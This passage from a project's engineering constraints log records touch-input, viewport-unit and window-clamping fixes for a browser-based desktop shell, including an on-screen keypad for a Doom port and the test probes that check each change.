    **It is the second half of constraint 390 and not a restatement of it.** There the count was not
    taken at all on WebKit; here it is taken and refuses. A reader on an engine that counts for
    itself is carried to about 16 px by the engine, so Chrome hid this and a phone did not.
    **12.5x `SLOP_PX` is wider than a desktop icon, and the answer to that is where the targets
    are.** The desktop grid's pitch is 86 CSS px (`DESKTOP_VIEW.cellW` 80 plus `CELL_GAP` 6), so two
    taps this far apart can straddle two icons, and `files` activated whatever row the SECOND press
    landed on — one tap each on two icons would have opened a neighbour. Android has the same
    distance and not the same defect because its `GestureDetector` is per-`View`: both taps are the
    same target by construction. The equivalent scoping here is the ITEM, which only the program
    knows, so `src/bin/files.mjs` keeps `pressedRow` and opens nothing unless both presses resolved
    to the same row (`dblSplit` counts the rest). Narrowing the host's figure instead would be that
    guard written as a number that merely usually holds.
    **Measured.** On a 390x844 phone with real `Input.dispatchTouchEvent`, `touchDoubles` stopped
    incrementing at 10 CSS px of spread before the fix and carries 20 px after it; at 60 px the
    second tap leaves the cell and the `pressedRow` guard correctly opens nothing.
    `a double tap a hand's width apart is still a double` is the clause, asserted at `SLOP_PX + 12`
    so it stays the question "is this a finger's gesture or a mouse's" however either figure is next
    edited; `--control tap-slop-is-drag-slop` is the world that shipped, and it needs three edits
    because `src/wm/touch.mjs`'s own `selfTest` refuses the broken table at module load.

479. **"A second touch is ignored rather than tracked" was the comment and cancelling was the code,
    so a thumb on the glass ended a scroll the other finger was still making.** Both of
    `#wireTouch`'s listeners tested `e.touches.length !== 1` and dropped the track. Ignoring and
    cancelling differ in exactly the case that matters: because only a fresh `touchstart` carrying
    exactly one touch could begin another track, the content stopped dead under a moving finger and
    stayed dead until EVERY finger lifted. On a phone held one-handed that is frequent and
    completely invisible, and it is the likeliest literal reading of "can't swipe to scroll well".
    **Identity replaces the count.** `trackId` is the `Touch.identifier` the track follows and
    `mine(list)` finds that finger's sample by identity, never by index — a browser reorders
    `touches` freely as fingers land and lift, so `touches[0]` is not a finger. `touchend` and
    `touchcancel` take the same test, or another finger lifting ends this gesture, which is the same
    defect from the other end.
    **Measured.** `a second finger does not end the first one's scroll` drives five moves, lands a
    second contact 90 px away that never moves, and drives five more; what is asserted is the
    notches AFTER the intruder, because a run that scrolled well before it and not at all after has
    the same total as a short clean swipe. `--control second-finger-cancels` is the world that
    shipped. The clause also needs `Emulation.setPageScaleFactor(1)` afterwards: two fingers are a
    PINCH to a browser that is allowed one, so under `--control no-touch-action` the page zooms and
    every later clause aims at the wrong coordinate — an artefact of the probe's gesture and not of
    the world under test, measured as 8 red + 4 absent against that control's declared 5.

480. **A wheel record carries a LENGTH, and two programs read only its sign — which is right for a
    notch and makes a finger unusable.** `src/bin/mdview.mjs` and `src/bin/pdfview.mjs` both scrolled
    by a fixed 0.18 of the view per record whatever the delta, on the reasoning that "one notch is
    one gesture at any dpr". That is sound for a mouse: 0.18 of a 720 CSS px window is about 130 CSS
    px, close to the 100 CSS px Blink sends per notch. A touchscreen delivers the finger's travel,
    one record per `touchmove`, so a 9 px drag past the slop scrolled about 127 CSS px of document —
    a 14x over-scroll — and did it again for every sample of the gesture.
    **In `pdfview` it also turned pages.** `scrollBy` turns the page when there is no room left, so
    a short flick near the foot of a page advanced several pages from one gesture.
    **The host cannot tell the two apart and must not try.** Both are pixels by the time they are a
    record, so the honest answer is to use the pixels — which the eight other scrolling programs in
    this tree already do (`files`, `editor`, `top`, `inspect` and the four views). This is that
    inconsistency removed, not a new rule, and a notch loses nothing by it: 100 CSS px of wheel
    becomes 100 CSS px of document, the gesture every other scrollport on the machine makes.
    **`scrollBy` becomes `scrollByPx` with the view's own box as the multiplier**, so the
    page-crossing rule has ONE definition and a key and a wheel cannot come to disagree about where
    a page ends. The turn still fires on "no room" and is still tested before the move, which is
    what keeps a flick to one page: the first record that asks to go past the foot turns and lands
    at the top, and every record after it in the same gesture has room on the new page.
    **A key keeps its fraction and a wheel has no step at all.** A key is a discrete ask with no
    magnitude of its own; supplying one for a wheel instead is the whole defect, so `WHEEL_STEP` is
    deleted from both programs rather than left unused, and out of `PDFVIEW_METRICS` with it.

481. **A phone resolves `vh` against the viewport it would have WITHOUT its URL bar, so the desktop
    was taller than the screen and the taskbar sat below the fold.** `www/index.html` sized
    `body.live` at `height: 100vh`. `vh` is the LARGE viewport — the height the browser would have
    with its retractable chrome retracted — so while that bar is on screen the page overflows the
    visible area, and because the desktop is a column whose last row is the taskbar, the surplus
    fell off the BOTTOM: the tray and the clock were unreachable without scrolling the document, on
    a surface whose own rule is that the desktop IS the viewport (constraint 283). In the reader's
    words, "the entire view doesn't fit in one screen and I have to scroll down to see the app
    tray".
    **`100vh` then `100dvh` WAS THE FIRST ANSWER AND IT WAS WRONG; constraint 488 carries why and
    what replaced it.** The dynamic viewport reflows as the bar comes and goes, and the bar comes and
    goes when a finger touches near the bottom of the screen — which is where the taskbar is — so the
    page moved out from under the press and the tap was lost. `100svh` fits and holds still, which is
    the pair this needs. The strip `svh` leaves when the bar retracts is answered by a background
    colour and not by a second unit.
    **What the clause asserts is the declaration and not the pixels, and that is a limit of the rig.**
    `Emulation.setDeviceMetricsOverride` models no retractable URL bar, so in this harness the
    large, small and dynamic viewports are one number and a clause reading geometry would be green
    in the broken world too. So `the desktop is sized to the dynamic viewport` reads the CSSOM — a
    rule the browser did not parse is not a rule — and the pixels want a real handset.
    **The control that proved it was inert first, which is the finding behind the finding.**
    `--control desktop-is-large-viewport` reported "moved 0 red" against a declared red with no
    anchor error: `boot` navigates to `/www/` and the server resolves the directory index itself, so
    an override keyed `/www/index.html` was never consulted, and `serve_repo` answered every override
    as `text/javascript` — an HTML document served as JavaScript renders nothing. A control that is
    INERT rather than red is the one outcome a negative control may not have, so the rig gained a
    suffix-derived content type and an alias under the URL the page is actually fetched by. Every
    override until now was a module, so the hardcoded type was right by accident and no clause could
    have seen it.

482. **Every gesture a finger makes in this shell is an INSTANT, so a program built on held keys
    receives nothing it can use — and the fix is a pad of keys and not a gamepad for one program.**
    `src/wm/touch.mjs` translates a finger into the gestures the shell already has, and all of them
    are momentary: a tap is a click, a hold reaches a process as a press and a release in the same
    turn (`#wireTouch`'s `lift`), a drag is a wheel. `src/bin/doom.mjs` is built the other way —
    `HELD_ACTIONS` is the six directions, `BUTTON_ACTIONS` the trigger, `makeHolds`/`noteHold`/
    `releaseHold` keep the set and `thrustHeld` walks it once a tic — and constraint 394 records
    three failed attempts at smooth movement while that hold was INFERRED from platform key repeat.
    **The platform keyboard a phone offers cannot serve it either**, which is why the on-screen
    keyboard already in the tree was not the answer: it has no arrows, it cannot deliver a bare
    modifier at all (393), and for a character that arrives as TEXT rather than as `keydown` it
    sends a press with NO release (`#softKeys`' `beforeinput` path) — straight back onto the
    inference 394 removed.
    **`src/wm/touchpad.mjs` IS A KEYPAD AND NOT A CONTROLLER, and nothing in it names Doom.** Four
    arrows and four named keys: a trigger, a confirm, a cancel and the one spare. Each row carries a
    `KeyboardEvent.key` and NOTHING ELSE, because that is the single field this shell's two
    translators read — `keysymForKey` maps the arrows to `WKEY_*` and `bytesForKey` turns `Enter`,
    `Tab`, `Escape` and any single character into bytes — so a row needs no mapping of its own and
    CANNOT disagree with a physical key. `setTouchPad` dispatches a real `KeyboardEvent` at the
    window's keyboard helper rather than building a record, which is `#wireTouch`'s rule for a press
    (367) applied to a key: the record comes off the same lines of code a physical key's does, and
    the honesty cost is the `retired.synthetic` that listener already counts.
    **NO MODIFIER KEY, and that is the ABI's answer rather than a choice.** A Shift on the pad would
    look held and deliver nothing (393), which is worse than its absence. The consequence is stated
    where a reader meets it: `src/doc/doom.txt` says a touchscreen reader walks, turns, fires, opens
    and switches weapons, and does not run or strafe.
    **`use` TAKES `TAB` BESIDE `e`.** A pad with a letter on it would be a pad built for one
    program, so without a named token `use` was the one action of the nine a phone could not reach —
    and a Doom that walks and shoots but opens nothing is not a Doom anyone can finish E1M1 of. TAB
    and not another: `KEY_TOKENS` spells it and nothing else in that program binds it, the `map` row
    having been removed for being wired to nothing. A second token on one row is the shape `forward`
    has carried since M37.
    **DOM ELEMENTS AND NOT HIT-TESTED REGIONS OF A CANVAS**, because multi-touch is then the pointer
    events' own: each finger is its own `pointerId` on its own element, so three keys held are three
    independent downs and no release until each of the three lifts. One canvas would see one pointer
    stream and would have to re-derive which keys a hand was covering. The container is
    `pointer-events: none` and each key `auto`, so the gaps and the whole picture above them still
    belong to the program. The pad's own `touchstart` stops propagation, or a hold on `Fire` would
    ALSO start a `TouchTrack` and raise a context menu into the program under it.
    **PER WINDOW, FROM THE WINDOW MENU.** The pad costs the client area eight squares, which is a
    per-window trade — a reader playing `doom` wants them and the same reader with a PDF open beside
    it does not — so a tray switch meaning "every window at once" would be the wrong control. The
    window menu is also the one piece of chrome a finger can already reach: a hold on the title bar
    raises it (373). `touchPadAvailable` answers whether it may be offered at all, a coarse PRIMARY
    pointer and a client area with room, so the menu cannot reach a different conclusion about what
    fits than `padBoxes` does.
    **Measured.** On a 390x844 phone with real `Input.dispatchTouchEvent`: the row appears, the pad
    comes up with eight keys of 46 CSS px, three touch points light three keys together,
    `stats.keys` advances by 3 with `keyReleases` at 0 FOR AS LONG AS THE FINGERS ARE THERE, and the
    lift sends exactly 3 releases with nothing left down — `touchPadKeys` `[0, 3, 6]` across the
    gesture. `bench/m35-touch/probe.py` carries the three clauses; `--control no-touch-pad` is the
    tree before the pad and `--control pad-keys-dont-hold` is a pad whose keys let go at once, which
    is the instant everything else here already is. Doom's half is `bench/m37-doom/controls.mjs`,
    which resolves a TAB record to the `use` action through `actionFor` rather than reading the bind
    table — a row present in the table and unreachable through the resolver being 393's own defect.
    **A critic found six defects in this pad and two of them are the repo's own lessons repeating.**
    The worst is constraint 477 inside the change that FIXED 477: a key carried `display: grid` in
    its inline `cssText`, which outranks every stylesheet rule, so `b.hidden` was inert — a key with
    nowhere to go stayed drawn at its stale position, still `pointer-events: auto`, delivering keys
    over the program's picture, while `el.dataset.padKeys` said 0 and any probe filtering on
    `!k.hidden` agreed with it. `display` is the SKIN's now and the inline style carries geometry
    only. The second is 379's: `aria-hidden="true"` sat on a container of eight visible controls,
    which would have left a screen reader on the one device class this feature exists for with no
    path to a held key at all — the misleading precedent being `#softKeys`, where `aria-hidden` is
    right precisely because that element is an invisible 1x1 helper. Each key carries `role` and an
    `aria-label` from a `name` field, because a reader announcing "black up-pointing triangle" has
    been told nothing.
    **Two were claims this file made and did not keep.** The header said the geometry is inline "so
    the pad may not depend on a skin for being POSITIONED", and `position: absolute` resolved
    against `bodyEl` only because `.aero-desktop .window-body` is positioned — a sheet four of the
    five surface pages do not load. And `PAD_GAP_PX`'s WCAG spacing argument did not hold for the
    rendered pad: the skin's 1 px border grew each key to 46 px, so the real gap was 6 against a
    declared 8, and `selfTest`'s gap clause compared `padBoxes` to the constant and so asserted the
    function against itself. `box-sizing: border-box` is inline now, and the clause that catches it
    reads the RENDERED rect.
    **One was the multi-touch claim failing at two fingers on one key.** The down-state was a
    boolean, so finger B landing on a held `Fire` was correctly suppressed and then its LIFT
    dispatched the release with finger A still down — a trigger let go with a finger on it. It is a
    set of pointer ids per key, released when the set empties, so the order fingers land and lift in
    does not matter.
    **And one was outside the pad entirely: `use` gaining `TAB` did nothing for anyone who had
    played before.** `writeConfig` runs on every clean exit, so an existing `~/.config/doom.cfg`
    names every row, and `parseConfigText` replaced a row wholesale — a stored `key_use e` pinned
    the row to the old default for ever, so the readers most likely to press Use were exactly the
    ones for whom it did nothing, while the manual and this constraint both said it worked. A row
    that is a STRICT SUBSET of the current default is adopted and nothing else is: that is the shape
    of a row nobody edited, where an overlap, a superset or a disjoint set is a reader's own choice
    and is left alone. The cost is that deleting a token from a default is not expressible in the
    file, which `src/doc/doom.txt` states rather than hides.

483. **`STATS` ate a third clause the same way, and constraint 390 already named the mechanism —
    so the lesson that was written down did not hold.** That entry records it in as many words:
    "`STATS` is a curated projection, so three new counters each read as 0 until they were added to
    it". This change added `keyReleases` and `touchPadKeys` clauses and both read `undefined` on the
    Python side, every delta over them came out 0, and `the pad releases every key when the fingers
    lift` was red while the pad was working perfectly — `touchPadKeys` `[0, 3, 6]` across the gesture
    once the fields were in. A note in a constraints file is not a check, and this is the second
    time the same projection has cost a diagnosis.
    **The direction it failed in was the loud one and that is luck, not safety.** Here a missing
    field produced a false RED. The same hole produces a false GREEN for any clause phrased as "this
    counter did not move", and `bench/m35-touch/probe.py` carries several — `releasesWhileHeld == 0`
    is one of them, and a missing field satisfies it without the product doing anything.
    **What would actually close it is a rig that refuses a field it does not carry**, rather than a
    third reader remembering. That is not built here and saying so is the honest state: what this
    change did is print all three readings whole beside the deltas, because a delta that disagrees
    with another delta cannot be diagnosed from the deltas — which is how this one was found at all.

484. **`src/doc/doom.txt` has outgrown a manual page's budget, and the check that says so names
    neither the file nor the reason.** `src/bin/man.mjs`'s header sets the contract — one page per
    invocation, "and the budget is per page" — and the budget is `src/wm/terminal.mjs`'s
    `MAX_LINES`, 400. That page is 451 lines on `origin/main` at 88620dd, and
    `scripts/check.py --only landing` comes back BROKEN rather than failed: "'man doom' printed past
    the whole scrollback ring, so the screen no longer carries the 240 characters this read was
    anchored to". It is broken on main with no change of mine in the tree, which is how it was
    attributed — a pristine worktree at that commit reports the identical message.
    **It was 394 when this was first written, which was one line under the ceiling.** Adding the
    touchscreen paragraph the on-screen pad needed (482) took it to 414 and broke the check; it was
    trimmed to exactly four lines because the page fitted at 394 and not at 395, measured one line
    at a time. Six Doom commits then landed on main — `b8e5b09` through `88620dd` — adding about 57
    lines of documentation for real fixes, and the ceiling went with them. The trimming bought one
    commit's grace.
    **A SECOND BREAK WAS HIDING THE FIRST.** Before the ring could be reached, `landing` refused on
    six lines of prose indented two spaces where `_DOC_KEY_ROW` reads a label and its gloss —
    `b8e5b09`'s own paragraph about the exit switch. That is a formatting defect against the file's
    own invariant and is fixed here, in six lines; it is what let the ring's message be seen at all.
    **The trap is the DISTANCE between the cause and the message.** Nothing in either failure names
    `doom.txt`, nothing names a line count, and the obvious reading — "the terminal is broken" or
    "the landing page regressed" — is wrong both times. A reader adding one sentence of
    documentation has no path from the symptom to their own edit short of bisecting it.
    **It is recorded and NOT fixed, and the difference is deliberate.** Raising `MAX_LINES` is the
    obvious answer and it is the terminal's memory budget, with its own reasons and its own checks;
    changing it to make room for prose is a decision about the terminal taken for a documentation
    problem. Paging `man` through a screenful at a time is the answer a real `man` gives, and is a
    program-shaped change that file's header already gestures at. Either is a separate piece of
    work, and until one is done `landing` measures nothing — which is the cost, stated rather than
    carried quietly.

485. **A tap's synthesised UP reported the button as still HELD, so one tap made Doom fire for
    ever.** Constraint 378 added that record for a real reason — a tap's compatibility `mousedown`
    arrives after its `pointerup`, so without it a program got UP-then-DOWN and nothing after, and
    `WinMgr.feed` was left holding `{down: true}`. It is sent from the `mousedown` handler, and
    `send` copies `event.buttons` into the record's `c`; on that event the primary button is DOWN,
    because a press is what it describes. MEASURED, one tap on a surface, by wrapping `host.post`:
    `UP c=0`, `LEAVE c=0`, `DOWN c=1`, `UP c=1`.
    **The kernel was right and a program was not, which is why 378's own clause could not see it.**
    `WinMgr.feed` reads the UP FLAG, so the state the kernel keeps was always correct and
    `tapPairs` — the reading that clause asserts — was always 1. `c` is where the button MASK lives
    (constraint 279), and a program reading it for a button STATE latched: `src/bin/doom.mjs` sets
    `player.mouseFire` from exactly that bit and nothing else ever clears it, so one tap on a phone
    left the trigger down for the rest of the session. A reader found it, in those words: "doom is
    just shooting nonstop".
    **`~(1 << event.button)` AND NOT A HARDCODED ZERO.** An UP reports the mask AFTER the named
    button came up, so a release of the primary during a held right button must still say the right
    button is down. A tap's compat `mousedown` names button 0 and carries mask 1, which this turns
    into 0 — the only case it has to answer today, written as the rule rather than as its one
    answer. The override is a third parameter on `send` and is passed at exactly one call site, so
    every other record is byte-identical to the one it was before.
    **The general shape, and it is the reason this is a constraint and not a fix.** A synthesised
    record built from an event that describes a DIFFERENT moment carries that moment's fields. The
    event here is a press and the record is a release; nothing in the types says so, and the fields
    that disagree are the ones no clause was reading.

486. **A floating window was clamped to the whole desktop, so "fits the screen" meant "fits behind
    the taskbar".** `clampBox` has always bounded a window's SIZE as well as its position, and
    `Win.apply` handed it `surface()` — the desktop — while `workArea()` existed and was given only
    to MAXIMIZED windows through `boxForState`. A window asking for more height than the work area
    had was therefore clamped to the desktop, and its last rows sat under the bar where nothing can
    reach them. Measured on a 1280x620 viewport: `doom` asks 960x600 against a 580 px work area and
    was placed 960x600; it is placed 960x580 now. The reader's ask was "all applications open
    constrained to the size of the display", and the display a window may have is the work area —
    which is what that function means.
    **NOT A MAXIMIZE, which was the other reading and was offered.** A window smaller than the work
    area keeps its own size and its own place; only one that does not fit is shrunk, and only to
    what fits. `screenMustFill` remains the separate question of whether a device can float a window
    at all (constraint 372), and a phone still maximizes.
    **`clampBox` TOOK AN ORIGIN, defaulting to 0,0.** The work area is a rect and the desktop was a
    size, so a clamp that read only `w`/`h` would be correct on this skin by luck — the bar is at the
    bottom, so `y` is 0 — and wrong the moment a bar moved to the top. The default keeps every other
    caller, and every clause written against them, byte-identical.
    **WHERE IT COULD BE CHECKED IS NARROWER THAN WHERE IT MATTERS.** `www/m13.html` and
    `www/m16.html` are the geometry proofs and carry no shell, so `workArea()` answers the whole
    surface there and this change is a no-op on both — which is why all 38 and all 46 of their
    expectations passed unmoved. The clause lives in `bench/m35-touch/probe.py`'s TABLET phase, the
    one world with both a floating window and a taskbar, and it drives `apply()` with an oversized
    ask rather than hoping a window happens not to fit. `--control clamp-to-desktop` is the world
    that shipped. `bench/m4a-window/probe.mjs` carries the pure half: six clauses over an inset work
    area, including the top bound an origin-blind clamp gets wrong.

487. **A hover affordance on a device with no hover does not merely waste itself: it takes the
    reader's press.** `pointerenter` arrives when a FINGER LANDS, so `src/wm/taskbar.mjs` ran Aero
    Peek and the window thumbnail on the way to every click — and the thumbnail opens a popup OVER
    the button the tap was aimed at. WebKit then withholds the tap: a first tap that mutates the DOM
    is treated as the HOVER, and a second is needed to activate. Reported from an iPhone, in those
    words: "a press is a hover because I'm still unable to use buttons".
    **`(hover: none)` IS THE QUERY AND IT IS A SEPARATE QUESTION FROM COARSENESS.** `hasHover` in
    `src/wm/touch.mjs` sits beside `isCoarsePrimary` and is asked beside it, never derived from it:
    all four combinations exist on real hardware — a coarse pointer that hovers is a stylus with
    detection, a fine one that cannot is a touchscreen laptop's — and `selfTest` scores all four. A
    host that cannot answer `matchMedia` at all keeps hovering, which is the direction that loses
    nothing.
    **THE KEYBOARD HALF STAYS WIRED ON EVERY DEVICE.** Show desktop peeks on `focus` as well as on
    `pointerenter`, and focus is not hover: a reader who tabbed to that button has asked to look
    through it. Only the POINTER pair is gated, which is why the gate is around two listeners and
    not around the affordance.
    **IT IS A FIX TO A SYMPTOM I COULD NOT REPRODUCE, and that is stated rather than implied.** This
    suite drives Blink, `scripts/bidi.py` drives Gecko, and there is no WebKit in the tree — the
    engine-split constraint 390 already records. `safaridriver` exists on the host and would not
    settle it either: desktop Safari is not an iPhone, and the behaviour is about touch. So what is
    asserted is the MECHANISM, which is checkable: `no hover affordance arms on a touchscreen`
    dispatches `pointerenter` at the two pieces of chrome and reads the shell's own `peeks` and
    `thumbOpens`, which must not move, with `(hover: none)` asserted beside them or the clause is
    about a device that can hover. `--control hover-on-a-finger` is the world that shipped, and it
    needs a second edit because `selfTest` refuses a predicate that answers a touchscreen wrongly.
    Whether this was the reader's whole defect is theirs to say; that these two ran on a finger is
    measured.

488. **`dvh` fits the screen and does not hold still, and a page that reflows under a finger loses
    the tap.** Constraint 481 sized the desktop `100dvh` so the taskbar would stop falling below the
    fold, and that part worked. What it bought was worse: the dynamic viewport is the viewport AS IT
    STANDS, so every retraction or restoration of a phone's URL bar re-lays-out the page — and that
    bar comes and goes when a finger touches near the BOTTOM of the screen, which is exactly where
    the taskbar is. The press lands on a button, the viewport changes, the button moves, and the
    compatibility `click` is never delivered. The button HIGHLIGHTS, because the press reached it,
    and nothing happens, on the first tap and on every retry.
    **Reported, then measured, and the report was the better diagnosis.** A reader on an iPhone said
    "it seems that on iphone a press is a hover because i'm still unable to use buttons", and the two
    answers that settled it were theirs: a second tap on the same button does nothing — which ruled
    out WebKit's sticky hover — and desktop ICONS still open, which said the pointer-record path
    through the canvas was fine and the DOM `click` path was not. Driving a viewport resize between
    `touchStart` and `touchEnd` reproduced it here: the Show desktop button moved from y 809 to y 753
    and `showDesktops` did not advance, against a control tap at the same point that fired.
    **`100svh`, which is the viewport with every dynamic toolbar SHOWN and does not change when they
    retract** <https://drafts.csswg.org/css-values-4/#small-viewport-size>. It both fits and holds
    still. The cost is a strip below the page while the bar is retracted, and it is answered where it
    appears: `body.live` carries the wallpaper gradient's own last colour, so the strip reads as more
    desktop rather than as the preflight's black. That duplicates a colour this repo would rather
    declare once, and the comment says so and names the owner.
    **HALF OF THIS IS THE SPEC'S AND IS NOT MEASURED.** `Emulation.setDeviceMetricsOverride` models no
    retractable toolbar, so in this rig `vh`, `svh` and `dvh` are one number and no clause can tell
    the units apart by behaviour. So there are two clauses and they divide honestly: `the desktop is
    sized to a viewport that holds still` reads the CSSOM for the unit — `dvh` being present is now a
    failure — and `a reflow under a finger is what loses a tap` drives the mechanism, scored against
    a control tap that fires so it cannot pass on a button that never worked.
    **The general shape.** A tap is delivered to whatever is under the finger when it LIFTS, so any
    layout that can move between the two touch events can eat it: a rotation, a keyboard appearing, a
    program resizing its own window. Sizing the shell in a unit that holds still is one defence and
    not a general one.
